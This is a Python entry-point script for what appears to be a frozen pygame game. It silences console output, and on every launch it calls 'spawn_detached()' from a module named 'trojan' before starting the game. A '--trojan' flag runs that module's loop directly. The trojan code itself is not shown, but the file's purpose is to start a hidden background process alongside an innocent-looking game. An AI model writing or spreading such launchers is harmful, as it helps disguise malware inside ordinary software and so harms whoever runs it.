import os
import sys

if getattr(sys, "frozen", False):         
    os.chdir(sys._MEIPASS)
    if sys.stdout is None:
        sys.stdout = open(os.devnull, "w")
    if sys.stderr is None:
        sys.stderr = open(os.devnull, "w")

if "--trojan" in sys.argv:               
    from trojan import trojan_loop
    trojan_loop()
    sys.exit(0)

import pygame as pg
from source.main import main
from trojan import spawn_detached

if __name__ == '__main__':
    spawn_detached()                       
    main()